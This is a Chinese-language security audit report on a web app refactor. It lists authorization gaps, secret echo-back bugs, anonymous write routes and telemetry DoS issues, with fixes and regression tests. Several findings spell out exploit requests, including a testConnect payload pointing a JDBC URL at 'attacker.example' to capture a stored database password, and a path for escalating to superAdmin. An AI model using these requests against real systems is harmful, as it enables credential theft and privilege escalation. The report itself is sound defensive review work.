# webapp 重构 P0–P6 后端审核报告

- 日期：2026-12-28
- 审核基线：`4bdc27155..69794edb7`（`HEAD = 69794edb7`）
- 报告落盘时仓库 HEAD：`418b85acc`。`69794edb7..HEAD` 只改了 5 个前端文件（`p6-4-copilot.spec.ts`、`global.css`、`tokens.css`、`eslint.config.js`、`chat.tsx`），无 Java/配置/脚本变化，本报告结论和行号对审核基线仍有效。
- 审查范围：以 Java、配置、构建脚本和验收文档为主，并抽查新 console 的调用假设；纯只读，未修改业务源码。
- 验证：运行 8 个受影响后端测试类，**56 项全部通过**（common 11、headless-server 12、launchers-common 33）。这些测试没有覆盖下列漏洞。以下触发路径按默认 standalone 配置（enable=true、include=/api、无额外网关）静态确认，未启动服务做 live exploit。

## 审核结论

**不通过，建议阻断合并 / 验收。** 分流、契约管线、P2 普通读路径和前端集成的主体改造质量总体不错；但 **“P2 全面脱敏完成”和“后端问题已挂账、已收口”两个结论不成立**。P2 新增的“密钥沿用”逻辑制造了新的真实密钥回显通道，P1 新增的匿名遥测可绕过限流；同时多条既有严重越权仍未被修复，而新控制台继续调用同一批后端接口。

---

## 一、阻断级（先修）

### 1. [本轮引入 · Critical] `updateChatModel` 将继承后的真实密钥直接放进 PUT 响应

- [ChatModelServiceImpl.java:89-103](../../../common/src/main/java/com/tencent/supersonic/common/service/impl/ChatModelServiceImpl.java#L89-L103)：`updateChatModel` 先调用 `inheritSecretKeysFromExisting(chatModel)`，随后直接 `return chatModel`。该方法没有做 `checkAdminPermission`，继承逻辑会把占位符换回库内真实 `apiKey`/`secretKey`。
- [ChatModelController.java:29-46](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/ChatModelController.java#L29-L46)：Controller 同时映射 `/api/chat/model` 与 `/openapi/chat/model`。在 `/openapi` 默认不鉴权的情况下，**无 token** 也能调用；登录后走 `/api` 也只需任意普通账号。
- 触发示例（其余字段可先 GET 列表取得）：`PUT /openapi/chat/model`，请求体包含 `{"id":1,"viewers":[],"config":{"apiKey":"******","secretKey":"******"}}` → 响应 `data.config.apiKey` / `secretKey` 变成库内真实值；也可以把替换后的 `baseUrl`、`admin`、可见性一并改掉。即使 `updateById` 没有成功，方法也已经返回了携带真实值的请求对象。
- **最小修复**：`updateChatModel` 先按 id 读取记录，执行与 `deleteChatModel` 相同的管理员/创建人权限校验；只在私有副本中沿用旧密，写完库存后再脱敏返回（或直接返回不含密钥的 DTO）。同一 Controller 的 create/testConnection 也要补对象权限。修改 `baseUrl` 时，应复用 `ChatModelDebugController` 的同源守卫，拒绝用占位符沿用旧密钥。
- **回归**：非 admin 更新他人模型 → 403；无 token `/openapi/chat/model` 写请求 → 401/403（或已移除映射 404）；合法占位符更新后响应仍为 `******`、库内旧密钥不变；改跨域 `baseUrl` 沿用占位符 → 4xx。

### 2. [本轮引入 · High] P2 的“留空沿用密码”让 Database 测试/更新入口可用任意 id 继承并外带库内密码

- [DatabaseServiceImpl.java:57-95](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/service/impl/DatabaseServiceImpl.java#L57-L95)：`testConnect` 只要 `id != null` 且 password 为空或 `"******"`，就读取该 id 的旧密码填回请求；`createOrUpdateDatabase` 也做同样继承。两处**都没有 `getDatabase(id, user)` / `checkAdminPermission`**，`user` 对 `testConnect` 基本未使用。
- [DatabaseController.java:40-56](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/DatabaseController.java#L40-L56) 只有登录拦截；[JdbcDataSourceUtils.java:55-56](../../../headless/core/src/main/java/com/tencent/supersonic/headless/core/utils/JdbcDataSourceUtils.java#L55-L56) 会将密码解密后，按请求的 `url`/`username` 连接。
- **利用方式**：已知任意库 id 后，普通登录用户 POST `testConnect`，body `{"id":<victim>,"type":"MYSQL","url":"jdbc:mysql://attacker.example:3306/x","username":"x","password":""}`，服务端就会把库内真实密码发给攻击者控制的 JDBC 服务器；`createOrUpdateDatabase` 还能直接改掉别人的 URL、admins、viewers，并保留旧密码，之后 SQL/test 调用就会连到攻击者地址。`getCatalogs`、`getDbNames`、`getTables`、`getColumns`、`listColumnsBySql` 等相邻 databaseId 入口同样未做对象权限。
- **最小修复**：带 id 的 `testConnect` 必须先做 `getDatabase(id, user)` 权限校验；更安全的做法是只提供“测试已保存连接”，忽略客户端传来的 URL/用户名（禁止用已存密码连任意地址）。`createOrUpdateDatabase` 按数据库 admin 校验；占位符沿用前校验 type/url/username 与旧记录一致；同时补 JDBC URL 白名单/SSRF 约束，并给元数据接口统一补权限。
- **回归**：非 owner/非 admin 使用他人 id 的 testConnect → 403；改 URL 同时用占位符 → 4xx；owner 用原连接测试成功；普通登录者读他人库的 getTables → 403。

### 3. [既有 · Critical；P2/P6 未识别并实际放大] `/openapi/**` 默认匿名，且多个破坏性写接口双挂载

- 认证配置默认 include 是 `/api`（[AuthenticationConfig.java:20](../../../auth/api/src/main/java/com/tencent/supersonic/auth/api/authentication/config/AuthenticationConfig.java#L20)），standalone 的 [s2-config.yaml:26-37](../../../launchers/standalone/src/main/resources/s2-config.yaml#L26-L37) 没有覆盖它；[DefaultAuthenticationInterceptor.java:43-46](../../../auth/authentication/src/main/java/com/tencent/supersonic/auth/authentication/interceptor/DefaultAuthenticationInterceptor.java#L43-L46) 对未命中 include 的 URI 直接返回放行，[HttpHeaderUserStrategy.java:44-46](../../../auth/authentication/src/main/java/com/tencent/supersonic/auth/authentication/strategy/HttpHeaderUserStrategy.java#L44-L46) 无 token 时返回 `visit` 用户。
- `/api` 与 `/openapi` 双挂载的 7 个 Controller 里，至少下列有写接口：[AgentController.java:25-49](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/rest/AgentController.java#L25-L49)（create/update 无 requireAdmin，delete 连 `UserHolder` 都没有）、[ChatModelController.java:29](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/ChatModelController.java#L29)、[DataSetController.java:28](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/DataSetController.java#L28)、[ChatConfigController.java:28](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/rest/ChatConfigController.java#L28)、[ChatController.java:17](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/rest/ChatController.java#L17)；另有 ChatQuery/Schema 的查询面。
- 后果：匿名可 `DELETE /openapi/chat/agent/1`、`PUT /openapi/chat/agent`（还会自动同步 active 版本）、`DELETE/PUT /openapi/semantic/dataSet/...`、`PUT /openapi/chat/conf` 等。P6 的验收只测了匿名 `GET /openapi/chat/agent/getAgentList` 返回 200 空列表（[p6-recon-slicing.md:235](../slices/p6-recon-slicing.md#L235)），据此得出“`/openapi` 前缀可用，不收紧”的结论，**不足以覆盖同前缀的写路由**。
- **最小修复**：所有写方法必须移出 `/openapi` 或纳入完整认证与对象授权；要保留外部查询能力，单独建只读白名单 Controller 并显式标注允许匿名的方法。不能只在 `/api` 上加权限。
- **回归**：对 `DELETE /openapi/chat/agent/{id}`、`PUT /openapi/chat/agent`、`PUT /openapi/chat/model`、`DELETE /openapi/semantic/dataSet/{id}` 的无 token 请求断言 401/403 且数据库不变。

### 4. [既有 · Critical；P5-3 已写明“纯前端门控”] `/api/semantic/parameter` 可读系统密钥，并可把任意登录用户提权为 superAdmin

- [SystemConfigController.java:17-28](../../../common/src/main/java/com/tencent/supersonic/common/rest/SystemConfigController.java#L17-L28) 的 GET/POST 没有 `UserHolder`，也没有任何管理员校验。GET 返回全部 `SystemConfig.parameters`，其中包括嵌入模型/向量库的 `apiKey`、`secretKey`、`password` 参数（如 [EmbeddingModelParameterConfig.java:30-36](../../../common/src/main/java/com/tencent/supersonic/common/config/EmbeddingModelParameterConfig.java#L30-L36)）。
- 更严重的是 [UserHolder.java:30-36](../../../auth/api/src/main/java/com/tencent/supersonic/auth/api/authentication/utils/UserHolder.java#L30-L36)：每次请求若用户名在 `SystemConfig.admins` 中，就把 `isAdmin` 置为 1。因此普通登录用户可 GET 配置 → 把自己加入 `admins` → POST 同 body → 下一请求即为 superAdmin；还能修改全部系统参数。该限制明确是 [p5-3-system-login.md:32](../slices/p5-3-system-login.md#L32) 所写的“后端 Controller 无鉴权注解，门控纯前端”，但前端拦截不能算后端权限边界。
- **最小修复**：GET/POST 均要求 superAdmin；把 `admins` 的修改剥离到单独的管理员管理接口并审计，不能随普通参数保存；对 password 型参数返回脱敏占位符；保存后失效权限缓存要可验证。至少先单独 hotfix，再进后续迭代。
- **回归**：普通用户 GET/POST → 403；修改自己名字进 admins 后下一请求仍非管理员；superAdmin 保存成功；GET 中 password 值不出现明文。

### 5. [既有 · High；P2 “统一脱敏”漏掉的 REST 出口] `GET /model/getModelDatabase/{modelId}` 仍返回真实数据库密码密文

- [ModelController.java:119-122](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/ModelController.java#L119-L122) 没有 `UserHolder`/模型权限，直接返回 [ModelServiceImpl.java:1612-1618](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/service/impl/ModelServiceImpl.java#L1612-L1618) 的结果；内部走 `databaseService.getDatabase(Long)` 与 [DatabaseConverter.java:56-60](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/utils/DatabaseConverter.java#L56-L60)，保留真实 password。
- P2 只在 `DatabaseController` 的 getDatabase/getDatabaseList/createOrUpdateDatabase 三个出口套了 `maskPassword`，这里的第四个出口漏了。返回的虽然不是明文，但密码是可逆 ECB 密文，而 [AESEncryptionUtil.java:24-27](../../../common/src/main/java/com/tencent/supersonic/common/util/AESEncryptionUtil.java#L24-L27) 的 key/IV 硬编码在仓库里，等同于凭据泄漏。
- **最小修复**：这个出口也 `maskPassword`；根治是 REST 响应 DTO 不含 password（内部仍用完整对象），同时给 getModelDatabase 补模型/数据库读权限。
- **回归**：任意登录者 GET 该路径得到 `password == "******"`；非 DB 权限用户 403；内部 executeSql/JDBC 仍拿到真实密文。

---

## 二、高优先级：P1 新增的匿名遥测可被当作 DoS 工具

### 6. [本轮引入 · High] 配额按请求计数、信任可伪造 XFF、无请求体/日志容量上限

- [TelemetryController.java:64](../../../launchers/common/src/main/java/com/tencent/supersonic/telemetry/TelemetryController.java#L64) 只在 `accepted == 0` 时 `tryAcquire(ipHash)`，因此一个含 20 条事件的请求只扣 1 个配额——文档写 120 条/分钟/IP，实际可收约 2400 条。`count.value++`（:114）还是非原子普通 int。
- :118-128 无条件取 `X-Forwarded-For` 第一跳；攻击者每请求换一个 XFF 就是新桶，轮换约 1 万次后 :110-113 直接 `rateLimiter.clear()`，把所有人的计数清零。一个真实 IP 的限额可以被完全绕过。
- :52 的 `@RequestBody JsonNode` 会先完整反序列化，完全解析完之后才检查 20 条/4096 字符上限；没有请求体字节上限，也没有流式限读。匿名大 JSON 数组可做内存 DoS。
- :59-72 接受任意事件 `type`，服务端无字段白名单/敏感正则兜底、`append` 丢弃超长事件也不反馈给 `accepted`。另外 `ConsoleRouteService` 生成真实 routing 行是顶层 `{"type":"routing",...}`，而 runbook 用 `.event.type=="routing"` 查询（[ops-runbook.md:38](ops-runbook.md#L38)）：真实 routing 行查不到，匿名客户端提交 `{type:"routing",...}` 却会被包装成 `.event.type=="routing"`，可污染回退/灰度指标。
- [logback-spring.xml:116-121](../../../launchers/standalone/src/main/resources/logback-spring.xml#L116-L121) 的 telemetry appender 只有 30 天 `maxHistory`，没有 `totalSizeCap`/单文件大小轮转；合法的 120 条×4KB 已经能产生约 0.7GB/日，配额绕过之后没有硬上限。
- **最小修复**：按本次实际接收事件数做原子配额（不足时整批拒绝或按余量收，并同步计数）；I/O 前设置请求体字节上限并流式解析；只信任受控代理的 XFF，否则用 `remoteAddr`，不要全表 `clear()`；对 `type` 做白名单并裁剪字段/服务端脱敏；日志 appender 加 `maxFileSize`+`totalSizeCap`；统一所有遥测行为 `{serverTs,ipHash,event}` 信封，routing 也走同一格式，并给 runbook 公开的 jq 查询加回归测试。
- **回归**：7 个请求×20 条只接受 120 条；并发线程不超限；固定 remoteAddr 换 XFF 仍只有 120 条；超过请求体上限返回 413；匿名提交 `type:routing` 不进入正式 routing 统计；超长事件不计入 accepted。

---

## 三、既有授权债：P0–P6 未解决，但新 console 继续依赖

以下都不是本轮 diff 引入，但“P0–P6 已完成”不能掩盖它们。新前端隐藏按钮/路由门控不构成安全边界，且其中一些已被 P2 的新沿用逻辑放大。

- **Agent 旧写路径绕过版本权限**：[AgentController.java:31-49](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/rest/AgentController.java#L31-L49) 的 create/update/delete 不 requireAdmin，update 还会自动同步 active 版本；新版本五接口的 admin 校验正常，但旧 `POST/PUT /api/chat/agent` 仍是可写的后门（[AgentServiceImpl.java:114-143](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/service/impl/AgentServiceImpl.java#L114-L143)、[:257-264](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/service/impl/AgentServiceImpl.java#L257-L264)）。应令旧写入也执行 requireAdmin 或直接下线，并让 delete 调同一权限服务。
- **Memory 无 Agent 级权限，且空过滤会全删**：[MemoryController.java:23-60](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/rest/MemoryController.java#L23-L60)、[MemoryServiceImpl.java:134-151](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/service/impl/MemoryServiceImpl.java#L134-L151)。任意登录用户可读/改任意 agent 记忆；`batchDelete` 在 ids 为空且 agentId 为空时生成无 WHERE 的查询，清空全部记忆。应按 agent 的 view/admin 权限过滤，并强制至少一个范围条件。
- **语义层对象级授权系统性缺失**：抽查 Domain/DataSet/Term/Model/Metric/Dimension/AuthGroup 的写接口，未见 requireAdmin/checkPermission（例：[DomainController.java:33-51](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/DomainController.java#L33-L51)、[DataSetController.java:42-54](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/DataSetController.java#L42-L54)、[TermController.java:30-55](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/TermController.java#L30-L55)、[MetricController.java:41-93](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/MetricController.java#L41-L93)、[AuthController.java:39-61](../../../auth/authorization/src/main/java/com/tencent/supersonic/auth/authorization/rest/AuthController.java#L39-L61)）。任意登录用户可按 id 修改/删除不可见对象、指标敏感度及授权组。应将对象授权下沉到 service，并逐个接口做非 admin 403 回归。
- **访问令牌 IDOR + 明文回传**：[UserController.java:118-132](../../../auth/authentication/src/main/java/com/tencent/supersonic/auth/authentication/rest/UserController.java#L118-L132) 的 `getUserToken(tokenId)`、`deleteUserToken(tokenId)` 不按当前用户/管理员校验，`getUserTokens` 返回的 Token 值也未脱敏（[DefaultUserAdaptor.java:312](../../../auth/authentication/src/main/java/com/tencent/supersonic/auth/authentication/adaptor/DefaultUserAdaptor.java#L312)）。任意登录用户可拿别人的长期 token 或撤销它。应只在创建响应给一次 token，读取/删除按 owner/superAdmin 校验。
- **Plugin 权限空壳**：[PluginController.java:46-50](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/rest/PluginController.java#L46-L50) 删除只依赖登录，[PluginServiceImpl.java:173-176](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/service/impl/PluginServiceImpl.java#L173-L176) 的 `authCheck` 直接返回全部插件，绕过 dataset 权限；删除后 agent.toolConfig 的插件引用、版本快照也不清理。应按可用 dataset 过滤，并加管理员/创建人授权，删除时做引用处理。
- **版本并发编辑静默覆盖**：`createVersion` 没有 `expectedVersion`/baseVersion，[AgentVersionServiceImpl.java:112-121](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/service/impl/AgentVersionServiceImpl.java#L112-L121) 是在行锁里基于当前快照生成下一版本；两个管理员同开 v3，后提交者会悄悄形成 v5。应在请求中带期望版本并在行锁事务内比较，不匹配返回 409。现有行锁/同版本号 409 只解决同版本竞态，不是旧编辑检测。
- **删除级联遗漏**：`deleteAgent` 后 `chat_memory`/`chat`/`chat_query` 仍保留 agentId 孤儿；`deleteDomain` 只预检模型/子域，不处理 dataset/term；`deleteModel` 不清 ModelRela/AuthGroup/viewInfo。产品确认保留策略后，要么级联删除，要么明确归档/禁用与展示策略。

---

## 四、中优先级：本轮新增的契约、分流与构建缺陷

### 7. [本轮引入] 分流决策与 404 兜底不共用同一规则

- [ConsoleRouteService.java:82-119](../../../launchers/common/src/main/java/com/tencent/supersonic/web/ConsoleRouteService.java#L82-L119) 在任何环境都会让 `s2_console` cookie 与 `rollout-percent` 生效，而计划 [webapp-refactor-plan.md:227](../webapp-refactor-plan.md#L227) 明确交付环境默认 auto 且忽略百分比与 cookie；[ConsoleRouteProperties.java:15-21](../../../launchers/common/src/main/java/com/tencent/supersonic/web/ConsoleRouteProperties.java#L15-L21) 也没有环境开关。非法模式值还会静默当 auto。
- [ErrorPageConfig.java:62-67](../../../launchers/common/src/main/java/com/tencent/supersonic/web/ErrorPageConfig.java#L62-L67) 的 404 兜底只调 `isManifestRoute`，而该方法只判总开关+清单（[ConsoleRouteService.java:59-64](../../../launchers/common/src/main/java/com/tencent/supersonic/web/ConsoleRouteService.java#L59-L64)），不看 cookie、rollout 和 bucket，也不打 routing 点。于是 `Cookie: s2_console=legacy` 或 rollout=0 时，`/webapp/model/anything.js` 这类清单前缀下带点的缺失资源仍会回新 index。
- **最小修**：抽一个无副作用、返回完整决策的纯函数，让 Filter、404 兜底和打点共用；为交付环境增加显式忽略覆盖项开关，并给非法模式 fail-fast。现有 `ErrorPageConfigTest` 把 `isManifestRoute` mock 掉了，必须改用真实服务补 cookie/percent/桶交互测试。

### 8. [本轮引入] 占位符语义不统一，清空/吊销可能静默失败

- `isSecretPlaceholder` 把 blank 也当沿用（[ChatModelServiceImpl.java:330-333](../../../common/src/main/java/com/tencent/supersonic/common/service/impl/ChatModelServiceImpl.java#L330-L333)），所以 PUT 传 `apiKey:""`/`secretKey:""` 不会清空；而 [ChatModelDebugController.java:93-105](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/rest/ChatModelDebugController.java#L93-L105) 把空串当显式清空，两栈语义矛盾。
- JSON 批量新记录只拒 apiKey 的 `"******"`，不拒 secretKey 占位符（[ChatModelServiceImpl.java:224-227](../../../common/src/main/java/com/tencent/supersonic/common/service/impl/ChatModelServiceImpl.java#L224-L227)）；数据库新连接只拒 blank、不拒 `"******"`（[DatabaseServiceImpl.java:88-90](../../../headless/server/src/main/java/com/tencent/supersonic/headless/server/service/impl/DatabaseServiceImpl.java#L88-L90)）；带空格占位符也能绕过精确 equals。
- **最小修**：抽统一 helper/枚举，固定四条规则：null → 明确 clear/keep 语义；空串 → 明确拒绝或清空；trim 后精确命中 `"******"` → 只允许既有记录沿用；新建一律拒占位符。各入口共用并补对应单测（PUT 空串、JSON 新建 secretKey 占位符、DB 新建 password 占位符）。

### 9. [本轮引入] 发布脚本可静默跳过新 console，甚至把旧 `console-dist` 打进 release 后返回 0

- [supersonic-build.sh:56-64](../../../assembly/bin/supersonic-build.sh#L56-L64) 只检查 console build 的退出码，`cp -r` 失败不检查；[supersonic-build.sh:88-90](../../../assembly/bin/supersonic-build.sh#L88-L90) `if [ -d console-dist ]` 失败时静默跳过，release 可以没有 `webapp-next` 但脚本仍成功。
- [supersonic-build.bat:38-42](../../../assembly/bin/supersonic-build.bat#L38-L42) 不检查 `call :build*` 的 ERRORLEVEL；buildConsole 失败后旧 `console-dist` 还在，[:144-146](../../../assembly/bin/supersonic-build.bat#L144-L146) 会把它搬进新 release；xcopy 也不检查结果。
- **最小修**：bat 每个 call 后 `if errorlevel 1 exit /b 1`，build 前先清 console-dist；sh 用 `set -e` 或逐命令检查；打包后断言 `webapp-next/index.html` 和 `route-manifest.json` 存在且 hash/dist 一致；packageRelease 不应以 `if exist` 静默跳过。同步更正 runbook 里“先复制 dist 到 target/classes 再 mvn package”的流程，因为 build.sh 的 `mvn clean package` 会抹掉它。

### 10. [本轮引入] OpenAPI 信封形状对了，但大量 `data` 类型仍是裸 `object`

- 用生成的 openapi.json 统计到 26 个操作 2xx `data` 为无属性 `object`，另有 15 个无字段约束 map。例 `POST /api/chat/query/searchAllAgent`：Controller 返回 `Object`（[ChatQueryController.java:42-48](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/rest/ChatQueryController.java#L42-L48)），实际 service 是 `List<SearchResult>`（[ChatQueryService.java:18](../../../chat/server/src/main/java/com/tencent/supersonic/chat/server/service/ChatQueryService.java#L18)），生成的 TS 是 `data?: Record<string, never>`（[openapi.d.ts](../../../webapp/apps/console/src/api/schema/openapi.d.ts)）。照生成类型使用会直接错。
- 另外契约没有 securitySchemes、401/403 错误响应，nullable 未表达；不影响当前手写 request 的成功路径，但不满足“契约即事实”的标准。
- **最小修**：把这些返回 `Object` 的 controller 方法收窄成具体 DTO/List；重新生成并加 CI 检查“2xx data 不得是无属性 object/map”；用 springdoc 声明 Authorization 与 4xx/错误信封。已有 `OpenApiEnvelopeCustomizer` 与 `ResponseAdvice` 对 DTO/String/无内容 2xx 的匹配我核对过，未发现错包或双包，无需重写。

---

## 五、验收文档需同步更正

- [capability-matrix.md:55](capability-matrix.md#L55) 的“REST 返回点 password 统一脱敏；数据库连接整改完成”不成立：还有 getModelDatabase 的未脱敏出口，数据库对象权限也没有修。
- [p2-fix-secrets-masking.md:68-72](../slices/p2-fix-secrets-masking.md#L68-L72) 对“读路径 mask 收口”的描述不能覆盖 update 响应回显和 /openapi 写面；[p6-recon-slicing.md:235](../slices/p6-recon-slicing.md#L235) 的 `/openapi` 结论只经过匿名 GET 验收，需撤回/改写。
- 文档多处把待办指向 `capability-matrix §8 后端整改清单`，但该文件实际只有 §1–§7，没有这个章节。应补一个真实的后端整改表（负责人/阻断级别/截止版本/验收测试），否则大量挂账在文档里是不可追踪的。
- 其它：`ops-runbook.md` 的 jq 查询与真实 routing 行结构不符；其“30 天滚动+gz 已足够”的容量结论不成立；`s2.webapp.console` 非法值静默 auto；bucket cookie 无 Secure/SameSite/contextPath。后几项可作低优先级加固一起做。

---

## 已核实不是问题（避免误报）

- `getChatModels`、`getChatModelJsonConfig` 的 `apiKey+secretKey` 脱敏，以及 `DatabaseController` 三个出口的 `maskPassword` 本身成立；内部 JDBC 使用真实密文的边界也对。
- `ChatModelDebugController` 的“先按可见性找到 saved、再按 id 取 raw 仅本地用”、同源校验、响应里的 masked effectiveConfig 是正确的；本轮的 raw 泄漏点是 update 响应，不是 debug。
- `ConsoleRouteService` 的分段前缀匹配、contextPath 剥离、manifest 缺失时留旧、`/webapp-next/**` 的 404 不回落新站，以及 WebConfig 的 assets immutable/index no-cache，均核过合理。
- `OpenApiEnvelopeCustomizer` 与 `ResponseAdvice` 对现有 DTO、String、void/HttpServletResponse 返回的 2xx 信封匹配；没有发现控制器返回 `ResultData` 的双层包装或流式/二进制返回被错包。
- 版本五个接口确实都有 requireAdmin，行锁 + `(agent_id, version)` 唯一键也确实能处理“同版本号”竞态；缺的只是旧编辑期望版本校验。Database 的 deleteDatabase 有 checkAdmin+模型引用阻止，executeSql 有 checkPermission；Domain 删除的模型/子域预检、Plugin 删除的 embedding 清理有效。`/api/telemetry` 已加 exclude 且未被 application.yaml 重复配置覆盖。

---

## 建议验收门槛

先修第 1–5 条并加对应的 401/403/回显脱敏回归测试，再补第 6 条遥测边界；随后把“既有授权债”中 Agent/Memory/语义层/访问令牌四项在正式对外前关闭，其余明确登记版本与负责人。只把“前端隐藏按钮”和当前 56 项绿测作为放行依据，风险过不了。
